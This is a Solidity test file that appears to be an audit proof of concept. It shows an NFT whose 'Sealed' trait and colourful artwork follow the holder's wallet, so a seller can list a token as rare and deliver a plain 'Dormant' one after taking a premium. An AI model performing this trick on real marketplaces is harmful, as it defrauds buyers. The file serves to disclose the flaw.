// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";
import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";

/// PoC: sealed-state-trait-follows-holder
///
/// The "State" trait (and the colour / crystal art) is computed from WHO HOLDS the Boy, not from
/// the Boy. It is published in the token's `attributes`, which marketplaces and rarity tools index
/// as a property of the token. A seller turns it on with a plain transfer into their own Seal (no
/// signature), lists or fills a "State: Sealed" offer, and the buyer's EOA receives a Boy whose
/// traits say "Dormant" and whose picture lost its colour and crystals.
contract SealedStateTraitFollowsHolderPoC is Base {
    address buyer = makeAddr("buyer (EOA)");

    function test_sealedTraitIsTheHoldersWallet_notTheBoy() public {
        // 1) Seller holds a cheap, dormant Boy in an EOA.
        Seal sellerSeal = _aliceSeal();
        _mint(alice, 1);
        string memory jsonDormant = _json(boys.tokenURI(1));
        assertEq(_state(jsonDormant), "Dormant");
        bytes32 traitsDormant = keccak256(bytes(_attributes(jsonDormant)));
        bytes32 imageDormant = keccak256(bytes(vm.parseJsonString(jsonDormant, ".image")));

        // 2) Seller flips the trait on: plain transfer into their own Seal, no signature at all.
        vm.prank(alice);
        uint256 g = gasleft();
        boys.transferFrom(alice, address(sellerSeal), 1);
        emit log_named_uint("gas to switch 'State' to 'Sealed' (plain transfer)", g - gasleft());

        string memory jsonListed = _json(boys.tokenURI(1));
        bytes32 traitsListed = keccak256(bytes(_attributes(jsonListed)));
        bytes32 imageListed = keccak256(bytes(vm.parseJsonString(jsonListed, ".image")));
        emit log_named_string("traits while listed from seller's Seal", _attributes(jsonListed));

        // The token's published traits changed although nothing about the token changed.
        assertEq(_state(jsonListed), "Sealed", "listing shows the rare 'Sealed' trait");
        assertTrue(traitsListed != traitsDormant, "traits follow the holder");
        assertTrue(imageListed != imageDormant, "colour + crystals (from the seller's key) appear");

        // 3) The Seal sells it (ERC-1271 order / Falcon execute); buyer pays a 'Sealed' premium.
        vm.deal(buyer, 1 ether);
        vm.prank(buyer);
        (bool ok,) = payable(address(sellerSeal)).call{value: 0.5 ether}(""); // stands in for the sale
        assertTrue(ok);
        _exec(
            sellerSeal,
            alicePk,
            _call(address(boys), 0, abi.encodeCall(IERC721.transferFrom, (address(sellerSeal), buyer, 1))),
            0
        );

        // 4) The buyer owns the Boy, but what they paid for did not come with it.
        assertEq(boys.ownerOf(1), buyer);
        string memory jsonBought = _json(boys.tokenURI(1));
        emit log_named_string("traits after the buyer receives it", _attributes(jsonBought));
        assertEq(_state(jsonBought), "Dormant", "buyer receives a Dormant Boy");
        assertTrue(keccak256(bytes(_attributes(jsonBought))) != traitsListed, "the traits the buyer paid for are gone");
        assertTrue(
            keccak256(bytes(vm.parseJsonString(jsonBought, ".image"))) != imageListed, "colour + crystals are gone"
        );
        assertEq(address(sellerSeal).balance, 0.5 ether, "seller keeps the premium");
    }

    // ------------------------------------------------------------ helpers

    /// Value of the "State" trait, or "" if the token publishes no such trait.
    function _state(string memory json) internal pure returns (string memory) {
        uint256 n = vm.parseJsonArrayLength(json, ".attributes");
        for (uint256 i; i < n; ++i) {
            string memory key = string.concat(".attributes[", vm.toString(i), "]");
            if (keccak256(bytes(vm.parseJsonString(json, string.concat(key, ".trait_type")))) == keccak256("State")) {
                return vm.parseJsonString(json, string.concat(key, ".value"));
            }
        }
        return "";
    }

    /// The raw `attributes` JSON (everything after `"attributes":`).
    function _attributes(string memory json) internal pure returns (string memory) {
        bytes memory j = bytes(json);
        bytes memory needle = bytes('"attributes":');
        for (uint256 i; i + needle.length <= j.length; ++i) {
            bool hit = true;
            for (uint256 k; k < needle.length; ++k) {
                if (j[i + k] != needle[k]) {
                    hit = false;
                    break;
                }
            }
            if (hit) {
                uint256 start = i + needle.length;
                bytes memory out = new bytes(j.length - start);
                for (uint256 k; k < out.length; ++k) {
                    out[k] = j[start + k];
                }
                return string(out);
            }
        }
        revert("no attributes");
    }

    function _json(string memory uri) internal pure returns (string memory) {
        bytes memory u = bytes(uri);
        uint256 p = bytes("data:application/json;base64,").length;
        bytes memory b64 = new bytes(u.length - p);
        for (uint256 i; i < b64.length; ++i) {
            b64[i] = u[p + i];
        }
        return string(_b64decode(b64));
    }

    function _b64decode(bytes memory data) internal pure returns (bytes memory out) {
        uint256 len = data.length;
        uint256 pad;
        if (len > 0 && data[len - 1] == "=") ++pad;
        if (len > 1 && data[len - 2] == "=") ++pad;
        out = new bytes(len / 4 * 3 - pad);
        uint256 o;
        for (uint256 i; i < len; i += 4) {
            uint256 v;
            for (uint256 k; k < 4; ++k) {
                v = (v << 6) | _b64val(data[i + k]);
            }
            for (uint256 k; k < 3 && o < out.length; ++k) {
                out[o++] = bytes1(uint8(v >> (16 - 8 * k)));
            }
        }
    }

    function _b64val(bytes1 c) internal pure returns (uint256) {
        uint8 x = uint8(c);
        if (x >= 65 && x <= 90) return x - 65;
        if (x >= 97 && x <= 122) return x - 71;
        if (x >= 48 && x <= 57) return x + 4;
        if (x == 43) return 62;
        if (x == 47) return 63;
        return 0; // '='
    }
}
